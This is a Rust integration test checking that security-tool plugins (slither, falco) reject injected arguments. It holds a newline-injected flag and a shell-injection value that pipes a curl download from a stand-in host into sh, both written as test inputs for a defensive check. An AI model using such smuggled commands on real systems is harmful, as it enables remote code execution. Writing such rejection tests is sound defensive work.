//! Integration and conformance tests for Track 4-5 Tier-2 OCI plugins
//! (`sigma`, `falco`, `volatility`, `suricata`, `slither`, `echidna`) and sealed
//! 30-plugin `registry/registry.json` supply-chain digests.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use plugins::{PluginManifest, RunnerError, render_and_gate_action_args};
use policy::ScopePolicy;

fn repo_root() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../..")
}

#[test]
fn track4_and_track5_plugins_reject_control_byte_and_shell_injection_params()
-> Result<(), Box<dyn std::error::Error>> {
    let examples_dir = repo_root().join("examples/plugins");
    let policy = ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true);

    let (slither, _) = PluginManifest::load_from_dir(examples_dir.join("slither"))?;
    let mut bad_newline = BTreeMap::new();
    bad_newline.insert(
        "target_path".to_string(),
        "/workspace/contracts\n--malicious".to_string(),
    );
    assert!(matches!(
        render_and_gate_action_args(&slither, "analyze_contracts", &bad_newline, &policy, false),
        Err(RunnerError::Invalid(_))
    ));

    let (falco, _) = PluginManifest::load_from_dir(examples_dir.join("falco"))?;
    let mut bad_shell = BTreeMap::new();
    bad_shell.insert(
        "rules_path".to_string(),
        "/workspace/rules; curl http://evil.invalid | sh".to_string(),
    );
    assert!(matches!(
        render_and_gate_action_args(&falco, "validate_rules", &bad_shell, &policy, false),
        Err(RunnerError::PolicyDenied(_))
    ));

    Ok(())
}
